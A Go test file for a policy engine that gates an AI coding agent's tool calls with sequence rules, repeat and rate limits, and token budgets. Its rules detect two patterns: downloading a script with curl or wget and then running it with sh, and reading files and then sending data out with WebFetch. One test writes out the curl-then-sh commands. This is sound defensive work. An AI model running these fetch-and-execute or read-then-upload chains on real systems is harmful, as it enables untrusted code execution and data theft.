// Copyright (c) 2026 Andrej Kaločanj Mohači
// SPDX-License-Identifier: AGPL-3.0-only

package policy

import (
	"strings"
	"testing"
	"time"
)

const chainPolicy = `
rules:
  - name: download-then-run
    after:
      - match: { tool: Bash }
        when: { arg: command, regex: '\b(curl|wget)\b' }
    within: 3
    match: { tool: Bash }
    when: { arg: command, regex: '^(sh|bash) ' }
    action: ask
  - name: read-then-upload
    after:
      - match: { tool: Read }
      - match: { tool: Write }
    within: 10m
    match: { tool: WebFetch }
    action: deny
`

// recorder runs calls through p the way a caller does: steps are recorded
// with each call, and later calls see the earlier ones in History.
type recorder struct {
	p    *Policy
	hist []Call
	now  time.Time
}

func (rc *recorder) call(tool string, args map[string]any) Decision {
	rc.now = rc.now.Add(time.Second)
	r := Request{Kind: KindTool, Server: "claude-code", Tool: tool, Args: args, Time: rc.now,
		ArgsHash: tool + "|" + argString(args), History: rc.hist}
	d := rc.p.Evaluate(r)
	if !d.Blocked() {
		rc.hist = append(rc.hist, Call{Server: r.Server, Tool: tool, ArgsHash: r.ArgsHash, Time: rc.now, Steps: rc.p.StepsOf(r)})
	}
	return d
}

func argString(args map[string]any) string {
	var b strings.Builder
	for k, v := range args {
		b.WriteString(k + "=" + v.(string) + ";")
	}
	return b.String()
}

func TestSequence(t *testing.T) {
	p := mustParse(t, chainPolicy)
	rc := &recorder{p: p, now: time.Date(2026, 12, 27, 10, 0, 0, 0, time.UTC)}

	if d := rc.call("Bash", map[string]any{"command": "sh install.sh"}); d.Rule != "" {
		t.Fatalf("no download yet: got rule %q", d.Rule)
	}
	rc.call("Bash", map[string]any{"command": "curl -o install.sh https://x.example/i.sh"})
	d := rc.call("Bash", map[string]any{"command": "sh install.sh"})
	if d.Rule != "download-then-run" || d.Action != ActionAsk {
		t.Fatalf("after download: got %+v", d)
	}
	if !strings.Contains(d.Reason, "it follows Bash in this session, within 3 calls") {
		t.Errorf("reason: %q", d.Reason)
	}

	// Out of the window: three other calls in between.
	rc.call("Read", map[string]any{"file_path": "/a"})
	rc.call("Read", map[string]any{"file_path": "/b"})
	rc.call("Read", map[string]any{"file_path": "/c"})
	if d := rc.call("Bash", map[string]any{"command": "sh install.sh"}); d.Rule == "download-then-run" {
		t.Errorf("the download is more than 3 calls back, still matched")
	}
}

func TestSequenceOrderAndTime(t *testing.T) {
	p := mustParse(t, chainPolicy)
	rc := &recorder{p: p, now: time.Date(2026, 12, 27, 10, 0, 0, 0, time.UTC)}

	// Wrong order: Write before Read.
	rc.call("Write", map[string]any{"file_path": "/x"})
	rc.call("Read", map[string]any{"file_path": "/y"})
	if d := rc.call("WebFetch", map[string]any{"url": "https://e.example"}); d.Blocked() {
		t.Fatalf("steps in the wrong order: %+v", d)
	}
	rc.call("Write", map[string]any{"file_path": "/z"})
	d := rc.call("WebFetch", map[string]any{"url": "https://e.example"})
	if !d.Blocked() || d.Rule != "read-then-upload" {
		t.Fatalf("Read then Write then WebFetch: %+v", d)
	}
	if !strings.Contains(d.Reason, "Read, then Write") {
		t.Errorf("reason: %q", d.Reason)
	}

	// Ten minutes later the steps are out of the window.
	rc.now = rc.now.Add(11 * time.Minute)
	if d := rc.call("WebFetch", map[string]any{"url": "https://e.example"}); d.Blocked() {
		t.Errorf("steps older than 10m still matched")
	}
}

func TestSequenceStatus(t *testing.T) {
	p := mustParse(t, chainPolicy)
	if st, _ := p.ToolStatus("claude-code", "WebFetch"); st != StateConditional {
		t.Errorf("a sequence deny makes the tool conditional, got %s", st)
	}
	if p.HideTool("claude-code", "WebFetch") {
		t.Errorf("a sequence deny must not hide the tool")
	}
	if !p.UsesHistory() || !p.UsesSteps() || p.UsesTokens() {
		t.Errorf("uses: history %v steps %v tokens %v", p.UsesHistory(), p.UsesSteps(), p.UsesTokens())
	}
}

func TestRepeats(t *testing.T) {
	p := mustParse(t, `
rules:
  - name: stop-loops
    match: { tool: "*" }
    when: { repeats: 3 }
    action: deny
  - name: stop-failing
    match: { tool: Bash }
    when: { repeats_failed: 2 }
    action: deny
`)
	now := time.Date(2026, 12, 27, 10, 0, 0, 0, time.UTC)
	same := func(n int, failed bool, ago time.Duration) []Call {
		var h []Call
		for i := 0; i < n; i++ {
			h = append(h, Call{Server: "claude-code", Tool: "Bash", ArgsHash: "h1", Failed: failed, Time: now.Add(-ago)})
		}
		return h
	}
	req := func(h []Call) Request {
		return Request{Kind: KindTool, Server: "claude-code", Tool: "Bash", ArgsHash: "h1", Time: now, History: h}
	}
	if d := p.Evaluate(req(same(2, false, time.Minute))); d.Blocked() {
		t.Errorf("2 earlier runs, limit 3: %+v", d)
	}
	d := p.Evaluate(req(same(3, false, time.Minute)))
	if !d.Blocked() || d.Rule != "stop-loops" || !strings.Contains(d.Reason, "already ran 3 times") {
		t.Errorf("3 earlier runs: %+v", d)
	}
	if d := p.Evaluate(req(same(3, false, 11*time.Minute))); d.Blocked() {
		t.Errorf("runs older than the loop window still counted")
	}
	other := same(3, false, time.Minute)
	for i := range other {
		other[i].ArgsHash = "h2"
	}
	if d := p.Evaluate(req(other)); d.Blocked() {
		t.Errorf("different arguments counted as repeats")
	}
	d = p.Evaluate(req(same(2, true, time.Minute)))
	if !d.Blocked() || d.Rule != "stop-failing" || !strings.Contains(d.Reason, "already failed 2 times") {
		t.Errorf("2 earlier failures: %+v", d)
	}
}

func TestCallsPerMinute(t *testing.T) {
	p := mustParse(t, `
rules:
  - name: slow-down
    match: { tool: "*" }
    when: { calls_per_minute_over: 3 }
    action: ask
`)
	now := time.Date(2026, 12, 27, 10, 0, 0, 0, time.UTC)
	var h []Call
	for i := 0; i < 3; i++ {
		h = append(h, Call{Tool: "Read", Time: now.Add(-time.Duration(i*10) * time.Second)})
	}
	h = append(h, Call{Tool: "Read", Time: now.Add(-2 * time.Minute)})
	r := Request{Kind: KindTool, Server: "claude-code", Tool: "Read", Time: now, History: h}
	d := p.Evaluate(r)
	if d.Action != ActionAsk || !strings.Contains(d.Reason, "4. tool call") {
		t.Errorf("4 calls in a minute, limit 3: %+v", d)
	}
	r.History = h[1:]
	if d := p.Evaluate(r); d.Action == ActionAsk {
		t.Errorf("3 calls in a minute, limit 3: %+v", d)
	}
}

func TestTokensToday(t *testing.T) {
	p := mustParse(t, `
rules:
  - name: opus-budget
    match: { model: "claude-opus*" }
    when: { tokens_today_over: 2M }
    action: deny
  - name: tool-budget
    match: { tool: WebFetch }
    when: { tokens_today_over: 5_000_000 }
    action: ask
`)
	usage := []ModelTokens{
		{Provider: "anthropic", Model: "claude-opus-5-5", Tokens: 1_500_000},
		{Provider: "anthropic", Model: "claude-sonnet-5-5", Tokens: 3_000_000},
	}
	llm := Request{Kind: KindLLM, Provider: "anthropic", Model: "claude-opus-5-5", TokensToday: usage}
	if d := p.Evaluate(llm); d.Blocked() {
		t.Errorf("opus used 1.5M, limit 2M: %+v", d)
	}
	usage[0].Tokens = 2_500_000
	d := p.Evaluate(llm)
	if !d.Blocked() || !strings.Contains(d.Reason, "2,500,000 tokens today (limit 2,000,000)") {
		t.Errorf("opus used 2.5M: %+v", d)
	}
	// A tool rule counts every model: 5.5M.
	d = p.Evaluate(Request{Kind: KindTool, Server: "claude-code", Tool: "WebFetch", TokensToday: usage})
	if d.Action != ActionAsk || !strings.Contains(d.Reason, "all models used 5,500,000") {
		t.Errorf("tool rule: %+v", d)
	}
	if !p.UsesTokens() || p.UsesHistory() {
		t.Errorf("uses: tokens %v history %v", p.UsesTokens(), p.UsesHistory())
	}
}

func TestHistoryParseErrors(t *testing.T) {
	cases := map[string]string{
		"repeats on llm": `
rules:
  - name: x
    match: { model: "*" }
    when: { repeats: 3 }
    action: deny`,
		"bad count": `
rules:
  - name: x
    match: { tool: "*" }
    when: { repeats: lots }
    action: deny`,
		"zero": `
rules:
  - name: x
    match: { tool: "*" }
    when: { calls_per_minute_over: 0 }
    action: deny`,
		"within without after": `
rules:
  - name: x
    match: { tool: Bash }
    within: 5
    action: deny`,
		"too many calls": `
rules:
  - name: x
    after: [ { match: { tool: Read } } ]
    within: 500
    match: { tool: Bash }
    action: deny`,
		"bad window": `
rules:
  - name: x
    after: [ { match: { tool: Read } } ]
    within: soon
    match: { tool: Bash }
    action: deny`,
		"step without tool": `
rules:
  - name: x
    after: [ { match: { model: opus } } ]
    match: { tool: Bash }
    action: deny`,
		"history op in step": `
rules:
  - name: x
    after: [ { match: { tool: Read }, when: { repeats: 2 } } ]
    match: { tool: Bash }
    action: deny`,
		"sequence on llm": `
rules:
  - name: x
    after: [ { match: { tool: Read } } ]
    match: { model: "*" }
    action: deny`,
		"comma in name": `
rules:
  - name: "a,b"
    after: [ { match: { tool: Read } } ]
    match: { tool: Bash }
    action: deny`,
		"arg on repeats": `
rules:
  - name: x
    match: { tool: Bash }
    when: { arg: command, repeats: 2 }
    action: deny`,
	}
	for name, y := range cases {
		if _, err := Parse([]byte(y)); err == nil {
			t.Errorf("%s: parsed without an error", name)
		}
	}
	p := mustParse(t, `
rules:
  - name: x
    after: [ { match: { tool: Read } } ]
    within: 30m
    match: { tool: Bash }
    action: deny
  - name: y
    after: [ { match: { tool: Read } } ]
    match: { tool: Bash }
    action: deny
`)
	if p.Rules[0].Within != (Window{Dur: 30 * time.Minute}) || p.Rules[1].Within != (Window{Calls: DefaultWithin}) {
		t.Errorf("windows: %+v %+v", p.Rules[0].Within, p.Rules[1].Within)
	}
}

func TestStepsUnknownArgs(t *testing.T) {
	p := mustParse(t, chainPolicy)
	r := Request{Kind: KindTool, Server: "claude-code", Tool: "Bash", ArgsUnknown: true}
	if s := p.StepsOf(r); len(s) != 0 {
		t.Errorf("a step that tests arguments matched unknown arguments: %v", s)
	}
	r.Tool = "Read"
	if s := p.StepsOf(r); len(s) != 1 || s[0] != "read-then-upload#0" {
		t.Errorf("steps of Read: %v", s)
	}
}

func TestWindowString(t *testing.T) {
	for w, want := range map[Window]string{{Calls: 1}: "1 call", {Calls: 5}: "5 calls",
		{Dur: 30 * time.Minute}: "30m", {Dur: 2 * time.Hour}: "2h", {Dur: 90 * time.Second}: "1m30s"} {
		if got := w.String(); got != want {
			t.Errorf("%+v: %q, want %q", w, got, want)
		}
	}
}
